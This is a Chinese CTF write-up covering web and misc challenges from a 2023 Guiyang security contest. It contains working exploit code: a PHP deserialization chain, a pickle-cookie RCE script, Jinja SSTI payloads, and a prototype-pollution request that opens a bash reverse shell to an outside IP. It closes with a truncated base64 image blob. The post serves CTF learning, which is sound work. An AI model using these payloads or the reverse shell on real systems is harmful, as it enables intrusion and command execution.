---
title: 贵阳大数据及网络安全精英对抗赛web&&misc
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2023/05/04/%E8%B4%B5%E9%98%B3%E5%A4%A7%E6%95%B0%E6%8D%AE%E5%8F%8A%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E7%B2%BE%E8%8B%B1%E5%AF%B9%E6%8A%97%E8%B5%9Bwebmisc
published_at: '2023-05-04'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 进决赛了，可以去贵阳面基顺便被暴打了🤡🤡 WEB pop 有一个 throw new Error(
license: 版权归原作者所有
content_hash: sha256:27121df21f7f98bff50d77b4aed4866943e257b5da1e3b7195343f346b042739
---

> **原文标题**：贵阳大数据及网络安全精英对抗赛web&&misc
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2023/05/04/%E8%B4%B5%E9%98%B3%E5%A4%A7%E6%95%B0%E6%8D%AE%E5%8F%8A%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E7%B2%BE%E8%8B%B1%E5%AF%B9%E6%8A%97%E8%B5%9Bwebmisc>
> **发布日期**：2023-05-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

进决赛了，可以去贵阳面基顺便被暴打了🤡🤡

![](./images/01.webp)

# WEB

## pop

```
 <?php
highlight_file(__FILE__);
class TT{
    public $key;
    public $c;
    public function __destruct(){
        echo $this->key;
    }
​
    public function __toString(){
        return "welcome";
    }
}
​
class JJ{
    public $obj;
    public function __toString(){
        ($this -> obj)();
        return "1";
    }
    public function evil($c){
        eval($c);
    }
    public function __sleep(){
        phpinfo();
    }
}
​
class MM{
    public $name;
    public $c;
    public function __invoke(){
        ($this->name)($this->c);
    }
    public function __toString(){
        return "ok,but wrong";
    }
    public function __call($a, $b){
        echo "Hacker!";
    }
}
$a = unserialize($_GET['bbb']);
throw new Error("NoNoNo");
```

有一个 `throw new Error("NoNoNo");` 限制，可以参考想到fast-destruct，提前触发destruct绕过去

```
TT::__destruct()
↓↓↓
JJ::__toString()
↓↓↓
MM::__invoke()
```

```
 <?php
class TT{
    public $key;
    public $c;
    public function __destruct(){
        echo $this->key;
    }
​
    public function __toString(){
        return "welcome";
    }
}
​
class JJ{
    public $obj;
    public function __toString(){
        ($this -> obj)();
        return "1";
    }
    public function evil($c){
        eval($c);
    }
}
​
class MM{
    public $name="system";
    public $c="cat /flag";
    public function __invoke(){
        ($this->name)($this->c);
    }
    public function __toString(){
        return "ok,but wrong";
    }
    public function __call($a, $b){
        echo "Hacker!";
    }
}
$t=new TT();
$t->key=new JJ();
$t->key->obj=new MM();
$t->key->obj->name="system";
$t->key->obj->c="cat /flag";
​
echo serialize($t);
#O:2:"TT":2:{s:3:"key";O:2:"JJ":1:{s:3:"obj";O:2:"MM":2:{s:4:"name";s:6:"system";s:1:"c";s:9:"cat /flag";}}s:1:"c";N;}
```

然后删一个括号触发fast-destruct：

```
?bbb=O:2:"TT":2:{s:3:"key";O:2:"JJ":1:{s:3:"obj";O:2:"MM":2:{s:4:"name";s:6:"system";s:1:"c";s:9:"cat /flag";}}s:1:"c";N;
```

## JUST_LFI

除了改了改名字基本上是<https://www.ek1ng.com/SEKAICTF2022.html>的原题

```
http://39.106.153.217:61473/look?file=../../../../../../app/app.py
```

读源码：

```
from bottle import route, run, template, request, response, error
from config.secret import key
import os
import re
​
​
@route("/")
def home():
    return template("index")
​
​
@route("/look")
def index():
    response.content_type = "text/plain; charset=UTF-8"
    param = request.query.file
    if re.search("^../app", param):
        return "大咩大咩！！！"
    req_path = os.path.join(os.getcwd() + "/look", param)
    try:
        with open(req_path) as f:
            fi = f.read()
    except Exception as e:
        return "Wuhu"
    return fi
​
​
@error(404)
def error404(error):
    return template("error")
​
​
@route("/login")
def index():
    try:
        session = request.get_cookie("user", secret=key)
        if not session or session["user"] == "ggg":
            session = {"user": "ggg"}
            response.set_cookie("name", session, secret=key)
            return template("guest", name=session["user"])
        if session["user"] == "admin":
            return template("admin", name=session["user"])
    except:
        return "baDDDDDDDDDdddddddddddddddd"
​
​
if __name__ == "__main__":
    os.chdir(os.path.dirname(__file__))
    run(host="0.0.0.0", port=8080)
```

```
http://39.106.153.217:61473/look?file=../../../../../../app/config/secret.py
```

读key:

```
key = "Th1sIIIIIIsAAAsecret"
```

所以直接改一改<https://www.norelect.ch/writeups/sekaictf2022/bottle_poem/>上那个脚本就能打：

```
import os, hmac, hashlib, base64, pickle, requests
​
def tob(s, enc='utf8'):
    if isinstance(s, str):
        return s.encode(enc)
    return b'' if s is None else bytes(s)
​
def touni(s, enc='utf8', err='strict'):
    if isinstance(s, bytes):
        return s.decode(enc, err)
    return str("" if s is None else s)
​
def create_cookie(name, value, secret):
    d = pickle.dumps([name, value], -1)
    encoded = base64.b64encode(d)
    sig = base64.b64encode(hmac.new(tob(secret), encoded, digestmod=hashlib.md5).digest())
    value = touni(tob('!') + sig + tob('?') + encoded)
    return value
​
class PickleRCE(object):
    def __reduce__(self):
        return (exec,("""
from bottle import response
import subprocess,base64
flag = subprocess.check_output('cat /f*', shell=True)
response.set_header('X-Flag',base64.b64encode(flag))
""",))
​
session = {"user": PickleRCE()}
cookie = create_cookie("user", session, "Th1sIIIIIIsAAAsecret")
​
r = requests.get("http://39.106.153.217:61473/login", cookies={"user": cookie})
print(base64.b64decode(r.headers["x-flag"]).decode("ascii"))
```

## JUST_PROTO

```
app.put('/bkup', (req, res) => {
    let date_stream = Buffer.from(JSON.stringify(date));
    const cmd = ba.redis_set + `date ${date_stream.toString('base64')}`;
    exec(cmd, (err,_,__) => {
        if (err) return res.json({ is_succ: false });
        res.json({ is_succ: true });
    });
});
```

注意到这里有一个exec(cmd, (err,_,__) 可以执行命令，并且const cmd = ba.redis_set + 一个值，我们观察到/set：

```
app.get('/set', (req, res) => {
    ba.bababa();
    const {token, key, val} = req.query;
    if (!ba.baba(token) || !val) return res.send("wrong");
    date[token][key] = val;
    res.json({ is_succ: true })
});
```

这里我们可以用date[token][key] = val; 进行原型链污染，让token=__proto__并且key=redis_set，因为val是一个可控的值，这样我们就可以污染ba.redis_set，然后用val传入想要执行的命令：

```
import requests
​
url = "http://39.106.65.214:28822/"
print(requests.get(f"{url}set?token=__proto__&key=redis_set&val=bash%20-c%20%27bash%20-i%20>%26%20%2Fdev%2Ftcp%2F43%2E153%2E175%2E155%2F9383%200>%261%27%3B").text)
```

## 仔细ping

扫路径扫到一个flag.php，ping那里直接执行命令读取即可拿到flag:

```
?ip=nl flag.php
```

## May_be

题目的意思其实就是一个无参数命令执行：

```
?a=eval(end(current(get_defined_vars())));&flag=system('nl /*f*');
```

可以看到一个 .ffffffIIIIIII44444444444gggg

```
?a=eval(end(current(get_defined_vars())));&flag=system('nl /*f*');
```

显示：

```
1 #flag单独写在某个文件中 2 #!/bin/bash 3 4 echo $1 > /.ffffffIIIIIII44444444444gggg
```

`>` 符号将标准输出流中的内容重定向到文本中 ，所以直接suid提权用cp把文件输出到标准输出流即可查看内容

```
?a=eval(end(current(get_defined_vars())));&flag=system('cp "/.ffffffIIIIIII44444444444gggg" /dev/stdout');
```

## notrce

```
c=cp /flag .
```

把flag复制到当前目录然后访问/flag即可拿到flag

## 完美网站

直接curl网站会提示你缺少一个参数n，并且n的范围是30-10以内的数值，网站里那个图片末尾提示了flag在ffffpq.php,base64编码后即ZmZmZnBxLnBocA==，以n为未知数爆破，然后img=ZmZmZnBxLnBocA==读取文件即可

![](./images/02.webp)

![](./images/03.webp)

## 不太喜欢flask的开发

使用tomcat:tomcat登录，以tomcat为密钥进行jwt伪造，加密脚本：

```
#!/usr/bin/env python3
""" Flask Session Cookie Decoder/Encoder """
__author__ = 'Wilson Sumanang, Alexandre ZANNI'
​
# standard imports
import sys
import zlib
from itsdangerous import base64_decode
import ast
​
# Abstract Base Classes (PEP 3119)
if sys.version_info[0] < 3: # < 3.0
    raise Exception('Must be using at least Python 3')
elif sys.version_info[0] == 3 and sys.version_info[1] < 4: # >= 3.0 && < 3.4
    from abc import ABCMeta, abstractmethod
else: # > 3.4
    from abc import ABC, abstractmethod
​
# Lib for argument parsing
import argparse
​
# external Imports
from flask.sessions import SecureCookieSessionInterface
​
class MockApp(object):
​
    def __init__(self, secret_key):
        self.secret_key = secret_key
​
if sys.version_info[0] == 3 and sys.version_info[1] < 4: # >= 3.0 && < 3.4
    class FSCM(metaclass=ABCMeta):
        def encode(secret_key, session_cookie_structure):
            """ Encode a Flask session cookie """
            try:
                app = MockApp(secret_key)
​
                session_cookie_structure = dict(ast.literal_eval(session_cookie_structure))
                si = SecureCookieSessionInterface()
                s = si.get_signing_serializer(app)
​
                return s.dumps(session_cookie_structure)
            except Exception as e:
                return "[Encoding error] {}".format(e)
                raise e
​
        def decode(session_cookie_value, secret_key=None):
            """ Decode a Flask cookie  """
            try:
                if(secret_key==None):
                    compressed = False
                    payload = session_cookie_value
​
                    if payload.startswith('.'):
                        compressed = True
                        payload = payload[1:]
​
                    data = payload.split(".")[0]
​
                    data = base64_decode(data)
                    if compressed:
                        data = zlib.decompress(data)
​
                    return data
                else:
                    app = MockApp(secret_key)
​
                    si = SecureCookieSessionInterface()
                    s = si.get_signing_serializer(app)
​
                    return s.loads(session_cookie_value)
            except Exception as e:
                return "[Decoding error] {}".format(e)
                raise e
else: # > 3.4
    class FSCM(ABC):
        def encode(secret_key, session_cookie_structure):
            """ Encode a Flask session cookie """
            try:
                app = MockApp(secret_key)
​
                session_cookie_structure = dict(ast.literal_eval(session_cookie_structure))
                si = SecureCookieSessionInterface()
                s = si.get_signing_serializer(app)
​
                return s.dumps(session_cookie_structure)
            except Exception as e:
                return "[Encoding error] {}".format(e)
                raise e
​
        def decode(session_cookie_value, secret_key=None):
            """ Decode a Flask cookie  """
            try:
                if(secret_key==None):
                    compressed = False
                    payload = session_cookie_value
​
                    if payload.startswith('.'):
                        compressed = True
                        payload = payload[1:]
​
                    data = payload.split(".")[0]
​
                    data = base64_decode(data)
                    if compressed:
                        data = zlib.decompress(data)
​
                    return data
                else:
                    app = MockApp(secret_key)
​
                    si = SecureCookieSessionInterface()
                    s = si.get_signing_serializer(app)
​
                    return s.loads(session_cookie_value)
            except Exception as e:
                return "[Decoding error] {}".format(e)
                raise e
​
​
if __name__ == "__main__":
    # Args are only relevant for __main__ usage

    ## Description for help
    parser = argparse.ArgumentParser(
                description='Flask Session Cookie Decoder/Encoder',
                epilog="Author : Wilson Sumanang, Alexandre ZANNI")
​
    ## prepare sub commands
    subparsers = parser.add_subparsers(help='sub-command help', dest='subcommand')
​
    ## create the parser for the encode command
    parser_encode = subparsers.add_parser('encode', help='encode')
    parser_encode.add_argument('-s', '--secret-key', metavar='<string>',
                                help='Secret key', required=True)
    parser_encode.add_argument('-t', '--cookie-structure', metavar='<string>',
                                help='Session cookie structure', required=True)
​
    ## create the parser for the decode command
    parser_decode = subparsers.add_parser('decode', help='decode')
    parser_decode.add_argument('-s', '--secret-key', metavar='<string>',
                                help='Secret key', required=False)
    parser_decode.add_argument('-c', '--cookie-value', metavar='<string>',
                                help='Session cookie value', required=True)
​
    ## get args
    args = parser.parse_args()
​
    ## find the option chosen
    if(args.subcommand == 'encode'):
        if(args.secret_key is not None and args.cookie_structure is not None):
            print(FSCM.encode(args.secret_key, args.cookie_structure))
    elif(args.subcommand == 'decode'):
        if(args.secret_key is not None and args.cookie_value is not None):
            print(FSCM.decode(args.cookie_value,args.secret_key))
        elif(args.cookie_value is not None):
            print(FSCM.decode(args.cookie_value))
​
```

得到

```
Cookie:access_token_cookie=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.MX2V32ixhq0AhoU6LAvI5hRtVXAqZsbqJsUAXlDSwiE
```

带上这个请求头后可以看见题目里有一个ssti的接口，对+_等进行了过滤，参考 [通用payload总结](http://1.12.48.9/47.html) ,拿个ssti payload一把梭

```
import requests
​
​
def getstr(s1):
    i1 = ""
    s5 = ""
    for i in s1:
        i1 += "i~"
        s5 += str(ord(i)) + ","
    i1 = i1.strip("~")
    s5 = s5.strip(",")
    s = f"(({i1})%({s5}))"
    return s
​
​
payload2 = """{% for i in ( ((g|lower|list|first|urlencode|first)~(g|lower|list|first|urlencode|last|lower)),) %}{% print ( """ + f"""lipsum|attr({getstr("__globals__")})|attr({getstr("__getitem__")})({getstr("os")})|attr({getstr("popen")})({getstr("cat ./app.py")})|attr({getstr("read")})()""" + """ ) %}{% endfor %}"""
url = "http://39.106.155.180:7856//search?flag=" + payload2
handler = {
    "Authorization": "Basic dG9tY2F0OnRvbWNhdA==",
}
cookie = {
    "access_token_cookie": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.MX2V32ixhq0AhoU6LAvI5hRtVXAqZsbqJsUAXlDSwiE"
}
result = requests.get(url, headers=handler, cookies=cookie)
print(result.text)
```

## it’s time

和上一题相比这道题环境里没有os模块，稍微改一改上一题的脚本即可：

```
import requests
​
​
def getstr(s1):
    i1 = ""
    s5 = ""
    for i in s1:
        i1 += "i~"
        s5 += str(ord(i)) + ","
    i1 = i1.strip("~")
    s5 = s5.strip(",")
    s = f"(({i1})%({s5}))"
    return s
​
​
payload2 = """{% for i in ( ((g|lower|list|first|urlencode|first)~(g|lower|list|first|urlencode|last|lower)),) %}{% print ( """ + f"""()|attr({getstr("__class__")})|attr({getstr("__bases__")})|attr({getstr("__getitem__")})(0)|attr({getstr("__subclasses__")})()|attr({getstr("__getitem__")})(117)|attr({getstr("__init__")})|attr({getstr("__globals__")})|attr({getstr("__getitem__")})({getstr("popen")})({getstr("cat /f*")})|attr({getstr("read")})()""" + """ ) %}{% endfor %}"""
​
url = "http://39.107.234.204:37282/?miniID=" + payload2
​
result = requests.get(url)
print(result.text)
```

# MISC

## 传说中的小黑

图片可以分离出一个zip压缩包，并且图片里有一段base64过的文字(这个网站是神中神的在线图片隐写一把梭网站：https://aperisolve.fr/)：

![](./images/04.webp)

base64得到flag{key=FFD8FFE0}，用FFD8FFE0可以解开压缩包，里面有一个flag，把flag文件的数据补上FFD8FFE0头即是一个二维码，扫描后得到flag:

![](./images/05.webp)

## wordexcelppt

把文件改zip后缀解压，在_rels/error.xml里找到base64数据：

```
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